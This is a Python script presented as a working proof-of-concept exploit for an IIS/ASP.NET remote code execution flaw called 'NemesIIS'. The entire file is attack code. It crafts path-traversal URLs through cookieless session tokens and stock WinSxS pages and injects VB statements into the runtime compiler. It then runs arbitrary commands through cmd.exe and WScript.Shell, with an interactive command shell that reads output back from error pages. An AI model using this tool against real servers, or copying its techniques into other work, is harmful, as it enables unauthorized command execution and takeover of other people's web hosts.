#!/usr/bin/env python3
"""Working CVE-2026-142748 (NemesIIS) VB CodeDOM RCE PoC.

By default this uses the application-independent cookieless rewrite, traversal,
and VB compiler chain to a stock WinSxS default.aspx. --known-page retains the
earlier carrier for a known VB-backed application endpoint.
"""

import argparse
import html
import random
import re
import socket
import ssl
import string
import sys
import urllib.parse
from pathlib import Path


SMART = "\u201d"
LS = "\u2028"
DEFAULT_COMPONENT_LENGTH = 230
DEFAULT_MULTIDOT_COUNTS = (8, 12, 16)
class Response:
    def __init__(self, raw):
        self.raw = raw
        head, _, self.body = raw.partition(b"\r\n\r\n")
        lines = head.split(b"\r\n")
        try:
            self.status = int(lines[0].split()[1])
        except Exception:
            self.status = 0
        self.headers = {}
        for line in lines[1:]:
            key, sep, value = line.partition(b":")
            if sep:
                self.headers[key.decode("latin1").lower()] = value.strip().decode("latin1")
        if "chunked" in self.headers.get("transfer-encoding", "").lower():
            self.body = decode_chunked(self.body)

    def text(self):
        return self.body.decode("utf-8", "replace")


def decode_chunked(body):
    out = bytearray()
    while body:
        line, sep, body = body.partition(b"\r\n")
        if not sep:
            break
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            break
        if size == 0 or len(body) < size + 2:
            break
        out.extend(body[:size])
        body = body[size + 2:]
    return bytes(out)


def raw_request(parsed, target, timeout=10.0, headers=None):
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    sock = socket.create_connection((parsed.hostname, port), timeout=timeout)
    sock.settimeout(timeout)
    if parsed.scheme == "https":
        sock = ssl._create_unverified_context().wrap_socket(sock, server_hostname=parsed.hostname)
    host = parsed.hostname if parsed.port is None else f"{parsed.hostname}:{parsed.port}"
    lines = [f"GET {target} HTTP/1.1", f"Host: {host}", "Connection: close"]
    for name, value in (headers or {}).items():
        if not re.fullmatch(r"[A-Za-z0-9-]{1,64}", name) or any(c in value for c in "\r\n"):
            raise ValueError("invalid HTTP header")
        lines.append(f"{name}: {value}")
    wire = ("\r\n".join(lines) + "\r\n\r\n").encode("latin1")
    sock.sendall(wire)
    out = bytearray()
    try:
        while True:
            chunk = sock.recv(65536)
            if not chunk:
                break
            out.extend(chunk)
    except socket.timeout:
        pass
    finally:
        sock.close()
    return Response(bytes(out)), wire


def normalize_root(path):
    path = "/" + path.strip("/")
    return "" if path == "/" else path


def session_details(parsed, timeout):
    """Get the application root and cookieless token from the normal redirect."""
    response, _ = raw_request(parsed, parsed.path or "/", timeout)
    location = response.headers.get("location", "")
    path = urllib.parse.urlsplit(location).path
    match = re.search(r"/\(S\(([-A-Za-z0-9_]{1,256})\)\)/", path, re.I)
    if not match:
        return None, None, response.status
    return normalize_root(path[: match.start()]), match.group(1), response.status


def vb_string(value):
    """A VB expression with path-sensitive characters emitted through Chr()."""
    unsafe = set('"\\/%#?:*<>|') | {SMART, "\u201c", "\u201e", "\uff02", "\r", "\n"}
    pieces, plain = [], []

    def flush():
        if plain:
            pieces.append(SMART + "".join(plain) + SMART)
            plain.clear()

    for char in value:
        if char in unsafe or ord(char) < 32 or ord(char) > 126:
            flush()
            if char == "\n":
                pieces.extend(("Chr(13)", "Chr(10)"))
            else:
                pieces.append(f"Chr({ord(char)})")
        else:
            plain.append(char)
    flush()
    if not pieces:
        return SMART + SMART

    def concat(items):
        if len(items) == 1:
            return items[0]
        if len(items) <= 4:
            return "String.Concat(" + ",".join(items) + ")"
        return "String.Concat(" + ",".join(items[:3]) + "," + concat(items[3:]) + ")"

    return concat(pieces)


def payload_core(statement):
    """The decoded VB breakout, before random left-padding is prepended."""
    guard = "N"
    injected = "Dim z=" + statement
    return (
        SMART + ",1)" + LS + f"#If Not {guard} Then" + LS + injected + LS
        + f"#Const {guard}=True" + LS + "#End If" + LS + "rem"
    )


def make_payload(statement, component_length):
    payload = payload_core(statement)
    if len(payload) > component_length:
        raise ValueError(
            f"VB payload is {len(payload)} decoded characters; this target's safe component "
            f"budget is {component_length}. Use a shorter command or raise --component-length."
        )
    padding = component_length - len(payload)
    nonce = "".join(random.choice(string.ascii_uppercase) for _ in range(min(6, padding)))
    return nonce + "P" * (padding - len(nonce)) + payload


def stock_payload(lines):
    """VB type-initializer breakout used by the application-independent chain."""
    suffix = "".join(random.choice(string.ascii_uppercase) for _ in range(5))
    return (
        ":" + SMART + ",1)" + LS + "#If P=0" + LS + "End Sub" + LS
        + "Shared Sub New" + LS + LS.join(lines) + LS + "End Sub" + LS
        + f"Sub R{suffix}(__ctrl)" + LS + "#Const P=1" + LS + "#EndIf" + LS + "'"
    )


def vb_string_compact(value):
    """Compact equivalent of vb_string for the tighter stock path segment."""
    unsafe = set('"\\/%#?:*<>|') | {SMART, "\u201c", "\u201e", "\uff02", "\r", "\n"}
    pieces, plain = [], []

    def flush():
        if plain:
            pieces.append(SMART + "".join(plain) + SMART)
            plain.clear()

    for char in value:
        if char in unsafe or ord(char) < 32 or ord(char) > 126:
            flush()
            if char == "\n":
                pieces.extend(("Chr(13)", "Chr(10)"))
            else:
                pieces.append(f"Chr({ord(char)})")
        else:
            plain.append(char)
    flush()
    return "&".join(pieces) if pieces else SMART + SMART


def stock_carrier_path(component, winsxs_component, multidots=8):
    """Build the public A+B+C carrier to a stock WinSxS default.aspx."""
    if not re.fullmatch(r"[A-Za-z0-9_.-]{1,180}", winsxs_component):
        raise ValueError("invalid WinSxS component")
    if len(component) > 250:
        raise ValueError(
            f"stock VB payload is {len(component)} decoded characters; use a shorter command"
        )
    quoted = urllib.parse.quote(component, safe=",()':")
    if not 3 <= multidots <= 40:
        raise ValueError("multidot count must be between 3 and 40")
    triples = "/".join(["..."] * multidots)
    # FilePath has one tainted component, the multi-dots, and four components
    # below the volume root. One additional parent cancels the stale '?' segment.
    parent_count = multidots + 6
    promoted = "\\.." * parent_count
    return (
        f"/(X(A))/{quoted}/{triples}/Windows/WinSxS/{winsxs_component}/default.aspx/"
        + ("s" * (parent_count * 3)) + "/..?" + promoted + "?x"
    )


def load_winsxs_components(path):
    values = []
    try:
        lines = Path(path).read_text(encoding="utf-8").splitlines()
    except (OSError, UnicodeError) as error:
        raise ValueError(f"cannot read WinSxS corpus {path!r}: {error}") from error
    for line_number, line in enumerate(lines, 1):
        value = line.partition("#")[0].strip()
        if not value:
            continue
        if not re.fullmatch(r"[A-Za-z0-9_.-]{1,180}", value):
            raise ValueError(f"invalid WinSxS component at {path}:{line_number}")
        if value not in values:
            values.append(value)
    if not values:
        raise ValueError(f"WinSxS corpus {path!r} contains no component names")
    return values


def stock_check_lines(nonce):
    return [
        "Dim r=HttpContext.Current.Response",
        "r.Headers(" + vb_string_compact("X-Nemesiis") + ")=" + vb_string_compact(nonce),
        "r.End",
    ]


def stock_command_lines():
    return [
        "Dim r=HttpContext.Current.Response",
        "Dim o=CreateObject(" + vb_string_compact("WScript.Shell")
        + ").Exec(HttpContext.Current.Request.Headers(" + vb_string_compact("X-Cmd") + "))",
        "r.Write(o.StdOut.ReadAll()):r.End",
    ]


def carrier_path(parsed, app_root, token, component):
    target = parsed.path or "/"
    app_root = normalize_root(app_root)
    if app_root and not (target == app_root or target.startswith(app_root + "/")):
        raise ValueError(f"target path {target!r} is not below application root {app_root!r}")
    relative = target[len(app_root):].lstrip("/")
    if "/" in relative:
        directory, leaf = relative.rsplit("/", 1)
        directory = "/" + directory
    else:
        directory, leaf = "", relative
    if not leaf.lower().endswith((".aspx", ".ashx", ".asmx")):
        raise ValueError("target must be an existing runtime-compiled ASP.NET endpoint")
    quoted = urllib.parse.quote(component, safe=",()")
    modifier = f"/(S({token}))" if token else ""
    return f"{app_root}{modifier}{directory}/{quoted}/..../{leaf}"


def statement_for_command(command):
    argument = "String.Concat(" + vb_string("/") + "," + vb_string("c ") + "," + vb_string(command) + ")"
    return "Diagnostics.Process.Start(" + vb_string("cmd") + "," + argument + ")"


def statement_for_output(command):
    shell = "String.Concat(" + vb_string("cmd ") + "," + vb_string("/") + "," + vb_string("c ") + "," + vb_string(command) + ")"
    output = "CreateObject(" + vb_string("WScript.Shell") + ").Exec(" + shell + ").StdOut.ReadAll()"
    return "CInt(String.Concat(" + output + "," + vb_string("N") + "))"


def statement_for_marker(name):
    if not re.fullmatch(r"[A-Za-z0-9_.-]{1,60}", name):
        raise ValueError("marker name must use only letters, digits, dot, dash, or underscore")
    return statement_for_command("echo NEMESIIS>%TEMP%\\" + name)


def body_error(response):
    body = html.unescape(response.text())
    for pattern in (
        r"Compiler Error Message:\s*</b>\s*([^<]{0,260})",
        r"Parser Error Message:\s*</b>\s*([^<]{0,260})",
        r"Requested URL:</td>\s*<td>([^<]{0,260})",
    ):
        match = re.search(pattern, body, re.I)
        if match:
            return re.sub(r"\s+", " ", match.group(1)).strip()
    return ""


def exception_output(response):
    body = html.unescape(response.text())
    def clean(value):
        value = re.sub(r"<br\s*/?>", "\n", value, flags=re.I)
        value = re.sub(r"<[^>]+>", "", value)
        return re.sub(r"\s+$", "", value)
    match = re.search(r'Conversion from string "(.*?)" to type', body, re.I | re.S)
    if match:
        return clean(match.group(1)).removesuffix("N")
    match = re.search(r"Requested value '(.*?) N142748' was not found", body, re.I | re.S)
    if match:
        return clean(match.group(1))
    match = re.search(r"Exception Details:\s*</b>\s*System\.Exception:\s*(.*?)<br", body, re.I | re.S)
    if not match:
        match = re.search(r"\[Exception:\s*(.*?)\]\s*", body, re.I | re.S)
    return clean(match.group(1)) if match else ""


def probe_carrier(parsed, app_root, token, component_length, timeout):
    """Send one oracle probe and report whether code actually ran.

    The probe echoes a random nonce through the error channel. If the nonce
    comes back, the injected statement executed on this exact carrier geometry,
    so a same-length same-token side-effecting statement will execute too.
    Returns (status, executed).
    """
    nonce = "V" + "".join(random.choice(string.ascii_uppercase + string.digits) for _ in range(7))
    component = make_payload(statement_for_output("echo " + nonce), component_length)
    path = carrier_path(parsed, app_root, token, component)
    response, _ = raw_request(parsed, path, timeout)
    return response.status, (nonce in exception_output(response))


def classify_probe(status, executed):
    if executed:
        return "verified"                    # code ran: nonce returned through the oracle
    if status == 404:
        return "unresolved"                  # alias did not resolve; a longer component may cross MAX_PATH
    if status in (301, 302, 303, 307, 308):
        return "redirect"                     # page redirected before our statement ran (try the token carrier)
    if status == 400:
        return "rejected"                     # carrier refused (bad request / segment ceiling)
    return "blind"                            # resolved (200/500/...), but the oracle is hidden by custom errors


def find_carrier(parsed, auto_root, auto_token, args, minimum, timeout):
    """Search component length and carrier mode for one that executes code.

    Returns (app_root, token, length, verdict, status, attempts) where verdict is
    'verified' (oracle confirmed execution), 'blind' (carrier resolved but the
    oracle is suppressed), or 'none' (nothing resolved).
    """
    pinned = args.component_length is not None
    base = max(minimum, args.component_length if pinned else DEFAULT_COMPONENT_LENGTH)
    lengths = [base] if pinned else [base + step for step in (0, 4, 8, 12, 16)]

    forced = args.use_cookieless or args.session_id is not None or args.app_root is not None
    if forced:
        token = args.session_id or auto_token
        root = args.app_root if args.app_root is not None else (auto_root or "")
        modes = [(root, token)]
    elif auto_token:
        modes = [("", None), (auto_root or "", auto_token)]   # direct first, then cookieless fallback
    else:
        modes = [("", None)]

    attempts, fallback = [], None
    for length in lengths:
        resolved_here = False
        for root, token in modes:
            try:
                status, executed = probe_carrier(parsed, root, token, length, timeout)
            except (ValueError, OSError):
                continue
            verdict = classify_probe(status, executed)
            attempts.append((length, "cookieless" if token else "direct", status, verdict))
            if verdict == "verified":
                return root, token, length, "verified", status, attempts
            if verdict != "unresolved":
                resolved_here = True
            if verdict == "blind" and fallback is None:
                fallback = (root, token, length, "blind", status)
        # If the alias never resolved at this length, a longer component may cross MAX_PATH;
        # if it resolved but could not verify, a longer component will not help, so stop.
        if resolved_here and fallback is not None:
            break
    if fallback:
        return (*fallback, attempts)
    return None, None, None, "none", 0, attempts


def interactive_shell(parsed, app_root, token, component_length, timeout):
    print("[+] error-based interactive command shell ready")
    while True:
        try:
            command = input("IIS-RCE> ").strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return
        if not command:
            continue
        if command.lower() in {"exit", "quit"}:
            return
        try:
            component = make_payload(statement_for_output(command), component_length)
            path = carrier_path(parsed, app_root, token, component)
            response, _ = raw_request(parsed, path, timeout)
        except Exception as error:
            print(f"[-] {type(error).__name__}: {error}")
            continue
        output = exception_output(response)
        if output:
            print(output, end="" if output.endswith("\n") else "\n")
        else:
            print(f"[-] HTTP {response.status}: no exception output (custom errors may be enabled)")


def command_header(command):
    if any(c in command for c in "\r\n"):
        raise ValueError("command cannot contain CR or LF")
    return {"X-Cmd": "cmd /d /c (" + command + ") 2>&1"}


def send_stock_request(parsed, winsxs_component, lines, timeout, print_request=False,
                       multidots=8, headers=None):
    component = stock_payload(lines)
    path = stock_carrier_path(component, winsxs_component, multidots)
    if print_request:
        print("GET " + path + " HTTP/1.1")
        for name, value in (headers or {}).items():
            print(name + ": " + value)
    response, _ = raw_request(parsed, path, timeout, headers)
    return response, path


def interactive_stock_shell(parsed, winsxs_component, multidots, timeout, print_request=False):
    print("[+] stock-page response-body interactive command shell ready")
    while True:
        try:
            command = input("IIS-RCE> ").strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return
        if not command:
            continue
        if command.lower() in {"exit", "quit"}:
            return
        try:
            response, _ = send_stock_request(
                parsed, winsxs_component, stock_command_lines(), timeout, print_request,
                multidots, command_header(command))
        except Exception as error:
            print(f"[-] {type(error).__name__}: {error}")
            continue
        output = response.text()
        if response.status == 200:
            print(output, end="" if not output or output.endswith("\n") else "\n")
        else:
            print(f"[-] HTTP {response.status}: command carrier did not verify")


def run_stock(parsed, args):
    """Run the application-independent chain against the stock WinSxS page."""
    if normalize_root(parsed.path or "/"):
        raise ValueError("stock mode targets the website root; pass only scheme://host[:port]")
    incompatible = args.use_cookieless or args.session_id is not None or args.app_root is not None
    if incompatible:
        raise ValueError("--use-cookieless, --session-id, and --app-root belong to --known-page mode")
    if args.component_length is not None:
        raise ValueError("--component-length belongs to --known-page mode")

    candidates = args.winsxs_component or load_winsxs_components(args.winsxs_list)
    multidot_counts = args.multidots or list(DEFAULT_MULTIDOT_COUNTS)
    retries = max(1, args.retries)
    check_only = args.check or (args.cmd is None and args.marker is None and not args.interactive)
    actual_command = None
    if args.cmd is not None:
        actual_command = args.cmd
    elif args.marker is not None:
        marker = args.marker or "nemesiis.txt"
        if not re.fullmatch(r"[A-Za-z0-9_.-]{1,60}", marker):
            raise ValueError("marker name must use only letters, digits, dot, dash, or underscore")
        actual_command = "echo NEMESIIS>%TEMP%\\" + marker

    if args.dry_run:
        lines = stock_check_lines("DRYRUN") if check_only else stock_command_lines()
        component = stock_payload(lines)
        path = stock_carrier_path(component, candidates[0], multidot_counts[0])
        print(f"[*] carrier=stock-winsxs; component={len(component)}; raw request-target={len(path)}; "
              f"multidots={multidot_counts[0]}")
        if args.print_request:
            print("GET " + path + " HTTP/1.1")
            if not check_only:
                print("X-Cmd: " + command_header(actual_command or "whoami")["X-Cmd"])
        return 0

    if args.no_verify:
        candidate = candidates[0]
        multidots = multidot_counts[0]
        if args.interactive:
            print("[!] --no-verify: the response-body command channel is unverified.")
            return interactive_stock_shell(parsed, candidate, multidots, args.timeout, args.print_request)
        if check_only:
            nonce = "V" + "".join(random.choice(string.ascii_uppercase + string.digits) for _ in range(9))
            lines = stock_check_lines(nonce)
            headers = None
        else:
            lines = stock_command_lines()
            headers = command_header(actual_command)
        response, _ = send_stock_request(parsed, candidate, lines, args.timeout, args.print_request,
                                         multidots, headers)
        if check_only and response.headers.get("x-nemesiis") == nonce:
            print(f"[+] application-independent execution verified; HTTP {response.status}")
            return 0
        if not check_only and response.status == 200:
            output = response.text()
            if output:
                print(output, end="" if output.endswith("\n") else "\n")
            print("[+] command completed through the one-request stock carrier")
            return 0
        print(f"[!] stock exploit dispatched BLIND; HTTP {response.status}; confirm out of band")
        return 1

    selected = None
    print(f"[*] probing {len(candidates)} stock components across "
          f"{','.join(map(str, multidot_counts))} multi-dot profiles...")
    for current in candidates:
        for multidots in multidot_counts:
            for attempt in range(1, retries + 1):
                nonce = "V" + "".join(random.choice(string.ascii_uppercase + string.digits) for _ in range(9))
                lines = stock_check_lines(nonce)
                try:
                    response, _ = send_stock_request(
                        parsed, current, lines, args.timeout, args.print_request, multidots)
                    status = response.status
                    executed = response.headers.get("x-nemesiis") == nonce
                    result = "verified" if executed else "not verified"
                except (ValueError, OSError) as error:
                    status, executed = 0, False
                    result = type(error).__name__
                print(f"      {current} dots={multidots} try={attempt}: "
                      f"{'HTTP ' + str(status) if status else result} -> {result}")
                if executed:
                    selected = (current, multidots)
                    break
                # Missing components are deterministic; transient faults and managed
                # errors get a new stale-pointer layout/compiler key.
                if status == 404 or status not in (0, 400, 414, 500, 502, 503, 504):
                    break
            if selected:
                break
        if selected:
            break
    if selected is None:
        print("[-] stock carrier did not execute. Check the WinSxS component or patch state.")
        return 1

    candidate, multidots = selected
    print(f"[+] application-independent execution verified via {candidate}\\default.aspx "
          f"(multidots={multidots})")
    if check_only:
        return 0
    if args.interactive:
        return interactive_stock_shell(parsed, candidate, multidots, args.timeout, args.print_request)

    headers = command_header(actual_command)
    response, _ = send_stock_request(
        parsed, candidate, stock_command_lines(), args.timeout, args.print_request,
        multidots, headers)
    if response.status != 200:
        print(f"[-] command carrier failed with HTTP {response.status}; not retrying a side effect")
        return 1
    output = response.text()
    if output:
        print(output, end="" if output.endswith("\n") else "\n")
    target = "command" if args.cmd is not None else f"marker %TEMP%\\{args.marker}"
    print(f"[+] {target} completed through the verified stock carrier")
    return 0


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("target", help="website origin, or an existing VB endpoint with --known-page")
    action = parser.add_mutually_exclusive_group()
    action.add_argument("--cmd", help="execute a command through cmd.exe /c")
    action.add_argument("--marker", help="write an RCE marker with this name in %%TEMP%%")
    action.add_argument("--interactive", action="store_true", help="interactive command channel with returned stdout")
    action.add_argument("--check", action="store_true",
                        help="return a response-header marker (the default in stock mode)")
    parser.add_argument("--app-root", help="IIS application path, needed only with --use-cookieless")
    parser.add_argument("--session-id", help="explicit cookieless session id")
    parser.add_argument("--use-cookieless", action="store_true", help="force the cookieless-token carrier")
    parser.add_argument("--known-page", action="store_true",
                        help="use the earlier application-dependent known-page carrier")
    parser.add_argument("--winsxs-component", action="append",
                        help="WinSxS aspnet_webadmin directory to try in stock mode (repeatable)")
    parser.add_argument("--winsxs-list", default=str(Path(__file__).with_name("winsxs_list.txt")),
                        help="external stock-component corpus (default: winsxs_list.txt)")
    parser.add_argument("--multidots", action="append", type=int,
                        help="stock physical-root traversal depth to try (repeatable)")
    parser.add_argument("--retries", type=int, default=3,
                        help="retries per transient stock carrier response (default: 3)")
    parser.add_argument("--component-length", type=int, default=None,
                        help=f"pin the decoded component length (default: auto, starting at {DEFAULT_COMPONENT_LENGTH})")
    parser.add_argument("--no-verify", action="store_true",
                        help="skip oracle verification and auto-tuning; send one blind request")
    parser.add_argument("--timeout", type=float, default=10.0)
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--print-request", action="store_true")
    args = parser.parse_args()

    parsed = urllib.parse.urlsplit(args.target)
    if parsed.scheme not in {"http", "https"} or not parsed.hostname:
        parser.error("target must be an http(s) URL")

    if not args.known_page:
        try:
            return run_stock(parsed, args)
        except ValueError as error:
            parser.error(str(error))

    if args.check:
        parser.error("--check is the stock carrier's response-header oracle; drop --known-page")
    if args.winsxs_component:
        parser.error("--winsxs-component belongs to stock mode")
    if args.multidots:
        parser.error("--multidots belongs to stock mode")

    auto_root, auto_token, status = session_details(parsed, args.timeout)
    print(f"[*] normal target status={status}")

    # The statement actually sent (for --interactive, a whoami proxy, used only for sizing).
    try:
        if args.interactive:
            real_statement = statement_for_output("whoami")
        elif args.cmd is not None:
            real_statement = statement_for_command(args.cmd)
        else:
            real_statement = statement_for_marker(args.marker or "nemesiis.txt")
    except ValueError as error:
        parser.error(str(error))
    minimum = len(payload_core(real_statement))

    forced = args.use_cookieless or args.session_id is not None or args.app_root is not None
    if forced and auto_token is None and args.session_id is None:
        parser.error("cookieless mode needs a session id; pass --session-id or drop --use-cookieless")

    def send_real(root, token, length):
        component = make_payload(real_statement, length)
        path = carrier_path(parsed, root, token, component)
        if args.print_request and not args.interactive:
            print("GET " + path + " HTTP/1.1")
        response, _ = raw_request(parsed, path, args.timeout)
        detail = body_error(response)
        print(f"[+] exploit response: HTTP {response.status}" + (f" ({detail})" if detail else ""))
        return response

    # ---- fixed-geometry path: dry run, or an explicit single blind request ----
    if args.dry_run or args.no_verify:
        length = max(minimum, args.component_length or DEFAULT_COMPONENT_LENGTH)
        token = args.session_id or (auto_token if (args.use_cookieless or args.session_id) else None)
        root = args.app_root if args.app_root is not None else ((auto_root or "") if token else "")
        try:
            component = make_payload(real_statement, length)
            path = carrier_path(parsed, root, token, component)
        except ValueError as error:
            parser.error(str(error))
        print(f"[*] carrier={'cookieless' if token else 'direct'}; component={length}; "
              f"raw request-target={len(path)}"
              + (f"; app_root={normalize_root(root) or '/'}" if token else ""))
        if args.print_request:
            print("GET " + path + " HTTP/1.1")
        if args.dry_run:
            return 0
        if args.interactive:
            print("[!] --no-verify: the returned-output channel is unverified and may be empty.")
            return interactive_shell(parsed, root, token, length, args.timeout)
        response = send_real(root, token, length)
        if response.status >= 400:
            print("[-] request failed; verify any side effect out of band")
            return 1
        target = "command" if args.cmd is not None else f"marker %TEMP%\\{args.marker or 'nemesiis.txt'}"
        print(f"[!] {target} dispatched BLIND (--no-verify); confirm the side effect out of band")
        return 0

    # ---- default path: find a carrier that provably executes, then act on it ----
    print("[*] probing for an executing carrier (oracle = nonce echoed back through the error channel)...")
    root, token, length, verdict, pstatus, attempts = find_carrier(
        parsed, auto_root, auto_token, args, minimum, args.timeout)
    for probe_len, mode, probe_status, probe_verdict in attempts:
        print(f"      probe len={probe_len} {mode}: HTTP {probe_status} -> {probe_verdict}")

    if verdict == "none":
        print("[-] no working carrier found. Check preconditions: unpatched host, VB (not C#) page, "
              "runtime-compiled (not precompiled), debug=false.")
        return 1

    carrier = "cookieless" if token else "direct"
    where = (f"app_root={normalize_root(root) or '/'}; " if token else "")
    if verdict == "verified":
        print(f"[+] carrier={carrier}; component={length}; {where}"
              f"EXECUTION VERIFIED via error oracle (probe HTTP {pstatus})")
    elif pstatus >= 500:
        print(f"[!] carrier={carrier}; component={length}; {where}probe returned HTTP {pstatus} "
              f"but the oracle nonce did not come back — this may be a framework error, not your payload")
    else:
        print(f"[!] carrier={carrier}; component={length}; {where}resolved (probe HTTP {pstatus}) "
              f"but execution UNVERIFIED — custom errors likely hide the oracle")

    if args.interactive:
        if verdict != "verified":
            print("[!] returned output needs detailed errors; commands may come back empty.")
        return interactive_shell(parsed, root, token, length, args.timeout)

    try:
        response = send_real(root, token, length)
    except ValueError as error:
        parser.error(str(error))
    if response.status >= 400:
        print(f"[-] exploit request returned HTTP {response.status}; not executed")
        return 1

    target = "command" if args.cmd is not None else f"marker %TEMP%\\{args.marker or 'nemesiis.txt'}"
    if verdict == "verified":
        print(f"[+] {target} executed under the IIS app-pool identity (carrier verified)")
        return 0
    print(f"[!] {target} dispatched but UNVERIFIED; confirm the side effect out of band")
    return 0


if __name__ == "__main__":
    sys.exit(main())
